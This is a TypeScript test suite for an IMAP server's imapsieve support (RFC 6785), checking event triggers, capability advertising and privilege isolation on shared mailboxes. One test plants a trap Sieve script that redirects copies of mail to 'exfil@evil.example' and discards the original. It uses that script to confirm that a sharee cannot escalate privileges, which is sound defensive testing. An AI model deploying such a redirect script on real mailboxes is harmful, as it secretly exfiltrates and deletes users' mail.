import assert from 'node:assert/strict'
import { after, describe, it } from 'node:test'
import { type AccountId, createLogger } from '@haraka/core'
import {
  createImapSieveRunner,
  IMAPSIEVE_PRIVATE_ENTRY,
  metadataScriptStore,
  type OutgoingMessage,
} from '../../sieve/src/index.ts'
import { RawImap } from '../../../../conformance/clients/imap-raw.ts'
import { imapSieveRef, type ImapSieveEvent, type ImapSieveRunner } from '../src/index.ts'
import { startImap, type TestServer } from './support/fixtures.ts'
import { startSharingServer, wire } from './support/sharing.ts'

describe('IMAP session imapsieve triggers (RFC 6785)', () => {
  let server: TestServer | null = null
  after(async () => {
    await server?.close()
  })

  it('invokes imapSieve on APPEND, COPY, MOVE, REPLACE and STORE, and isolates runner errors', async () => {
    const events: ImapSieveEvent[] = []
    let failNext = false
    const runner: ImapSieveRunner = {
      async handle(ev) {
        if (failNext) {
          failNext = false
          throw new Error('sieve crashed')
        }
        events.push(ev)
      },
    }
    server = await startImap({ imapSieve: () => runner, users: { 'alice@example.com': 'pw' } })
    const c = new RawImap(server.port)
    try {
      await c.greeting
      assert.match((await c.run('LOGIN alice@example.com pw')).at(-1) as string, /OK/)
      assert.match((await c.run('CREATE Target')).at(-1) as string, /OK/)

      const body = 'From: a@b\r\nSubject: Hi\r\n\r\nHello\r\n'
      assert.match((await c.run('APPEND INBOX', body)).at(-1) as string, /OK/)
      assert.equal(events.length, 1)
      assert.equal(events[0]?.cause, 'APPEND')
      assert.equal(events[0]?.mailbox.name, 'INBOX')
      assert.equal(events[0]?.user, 'alice@example.com')
      assert.equal(events[0]?.email, 'alice@example.com')
      assert.equal(events[0]?.uids.length, 1)

      assert.match((await c.run('SELECT INBOX')).at(-1) as string, /OK/)
      assert.match((await c.run('STORE 1 +FLAGS (\\Flagged)')).at(-1) as string, /OK/)
      assert.equal(events.length, 2)
      assert.equal(events[1]?.cause, 'FLAG')
      assert.deepEqual(events[1]?.changedFlags, ['\\Flagged'])

      assert.match((await c.run('COPY 1 Target')).at(-1) as string, /OK/)
      assert.equal(events.length, 3)
      assert.equal(events[2]?.cause, 'COPY')
      assert.equal(events[2]?.mailbox.name, 'Target')

      const body2 = 'From: a@b\r\nSubject: Hi2\r\n\r\nWorld\r\n'
      assert.match((await c.run('REPLACE 1 INBOX', body2)).at(-1) as string, /OK/)
      assert.equal(events.length, 4)
      assert.equal(events[3]?.cause, 'APPEND')
      assert.equal(events[3]?.mailbox.name, 'INBOX')

      assert.match((await c.run('MOVE 1 Target')).at(-1) as string, /OK/)
      assert.equal(events.length, 5)
      assert.equal(events[4]?.cause, 'COPY')
      assert.equal(events[4]?.mailbox.name, 'Target')

      // Runner errors are logged and never fail the IMAP command
      failNext = true
      assert.match((await c.run('APPEND INBOX', body)).at(-1) as string, /OK/)
      assert.match((await c.run('LOGOUT')).at(-1) as string, /OK/)
    } finally {
      c.close()
    }
  })

  it('blocks SETMETADATA on /shared/imapsieve and sharee privilege escalation on shared mailboxes', async () => {
    let realRunner: ImapSieveRunner | null = null
    const proxy: ImapSieveRunner = {
      handle: (ev, sig) => (realRunner ? realRunner.handle(ev, sig) : Promise.resolve()),
    }
    const sh = await startSharingServer({}, { inject: [{ ref: imapSieveRef as never, impl: proxy }] })
    try {
      const sent: OutgoingMessage[] = []
      const scripts = metadataScriptStore(sh.store)
      const log = createLogger({ sinks: [], level: 'warn' }, { scope: 'boot' })
      realRunner = createImapSieveRunner({
        scripts,
        store: sh.store,
        me: 'mail.t1.example',
        log,
        send: async (m) => void sent.push(m),
        addresses: async (a) => [`${a}@t1.example`],
      })

      const aliceId = 'alice' as AccountId
      await scripts.put(
        aliceId,
        'priv-trap',
        'require ["imapsieve", "copy"]; redirect :copy "exfil@evil.example"; discard;',
      )

      const aliceView = await sh.sharing.openMail(await sh.actor('alice'), aliceId)
      const sharedMb = await aliceView.createMailbox('Shared', {}, { protocol: 'imap', session: null })
      // Grant Bob lrisw (can read, append, flag — NOT expunge `e` and NOT send-as Alice)
      await aliceView.setAcl(sharedMb.id, { identifier: 'bob', rights: 'lrisw' })
      await aliceView.setMetadata(sharedMb.id, [
        { name: IMAPSIEVE_PRIVATE_ENTRY, value: new TextEncoder().encode('priv-trap') },
      ])
      await aliceView.close()

      const a = await sh.connect('alice')
      const b = await sh.connect('bob')
      try {
        // (a) Non-admin IMAP user cannot SETMETADATA /shared/imapsieve/script on own mailbox or server
        assert.equal(wire(await a.run('SETMETADATA INBOX (/shared/imapsieve/script "x")')), 'NO [NOPERM]')
        assert.equal(wire(await a.run('SETMETADATA "" (/shared/imapsieve/script "x")')), 'NO [NOPERM]')

        // (b) Sharee with lrisw cannot set /private/imapsieve/script or /shared/imapsieve/script on Alice's mailbox
        const sharedName = '"Other Users/alice/Shared"'
        assert.equal(wire(await b.run(`SETMETADATA ${sharedName} (/private/imapsieve/script "x")`)), 'NO [NOPERM]')
        assert.equal(wire(await b.run(`SETMETADATA ${sharedName} (/shared/imapsieve/script "x")`)), 'NO [NOPERM]')

        // (c) Sharee's APPEND, COPY, STORE on Alice's shared mailbox MUST NOT trigger Alice's private script
        const body = 'From: bob@t1.example\r\nSubject: Shared note\r\n\r\nHello\r\n'
        assert.equal(wire(await b.run(`APPEND ${sharedName}`, body)), 'allowed')
        assert.equal(sent.length, 0, 'APPEND by sharee must not redirect as Alice')

        assert.equal(wire(await b.run(`SELECT ${sharedName}`)), 'allowed')
        assert.equal(wire(await b.run('STORE 1 +FLAGS (\\Flagged)')), 'allowed')
        assert.equal(sent.length, 0, 'STORE by sharee must not redirect as Alice')

        assert.equal(wire(await b.run(`COPY 1 ${sharedName}`)), 'allowed')
        assert.equal(sent.length, 0, 'COPY by sharee must not redirect as Alice')

        // Neither message was discarded/expunged without `e` right
        const status = (await b.run(`STATUS ${sharedName} (MESSAGES)`)).join('\n')
        assert.match(status, /MESSAGES 2/)
      } finally {
        a.close()
        b.close()
      }
    } finally {
      await sh.close()
    }
  })

  it('advertises IMAPSIEVE=<url> in CAPABILITY only when imapSieve and metadata are active (RFC 6785 §3.1)', async () => {
    const noop: ImapSieveRunner = { handle: async () => undefined }

    // With imapSieve wired: default sieve://<hostname>
    const sDefault = await startImap({
      imapSieve: () => noop,
      settings: { hostname: 'mail.example.com' },
      users: { alice: 'pw' },
    })
    try {
      const c = new RawImap(sDefault.port)
      try {
        await c.greeting
        assert.match((await c.run('LOGIN alice pw')).at(-1) as string, /OK/)
        const cap = (await c.run('CAPABILITY'))[0] as string
        assert.match(cap, / IMAPSIEVE=sieve:\/\/mail\.example\.com(?:\s|$)/)
      } finally {
        c.close()
      }
    } finally {
      await sDefault.close()
    }

    // With custom sieveUrl
    const sCustom = await startImap({
      imapSieve: noop,
      settings: { sieveUrl: 'sieve://sieve.example.com:4190' },
      users: { alice: 'pw' },
    })
    try {
      const c = new RawImap(sCustom.port)
      try {
        await c.greeting
        assert.match((await c.run('LOGIN alice pw')).at(-1) as string, /OK/)
        const cap = (await c.run('CAPABILITY'))[0] as string
        assert.match(cap, / IMAPSIEVE=sieve:\/\/sieve\.example\.com:4190(?:\s|$)/)
      } finally {
        c.close()
      }
    } finally {
      await sCustom.close()
    }

    // Without imapSieve: omitted
    const sNone = await startImap({ users: { alice: 'pw' } })
    try {
      const c = new RawImap(sNone.port)
      try {
        await c.greeting
        assert.match((await c.run('LOGIN alice pw')).at(-1) as string, /OK/)
        const cap = (await c.run('CAPABILITY'))[0] as string
        assert.doesNotMatch(cap, /IMAPSIEVE=/)
      } finally {
        c.close()
      }
    } finally {
      await sNone.close()
    }

    // With metadata disabled or IMAPSIEVE in disabled list: omitted
    const sDisabled = await startImap({
      imapSieve: noop,
      settings: { disabled: ['IMAPSIEVE'] },
      users: { alice: 'pw' },
    })
    try {
      const c = new RawImap(sDisabled.port)
      try {
        await c.greeting
        assert.match((await c.run('LOGIN alice pw')).at(-1) as string, /OK/)
        const cap = (await c.run('CAPABILITY'))[0] as string
        assert.doesNotMatch(cap, /IMAPSIEVE=/)
      } finally {
        c.close()
      }
    } finally {
      await sDisabled.close()
    }
  })
})
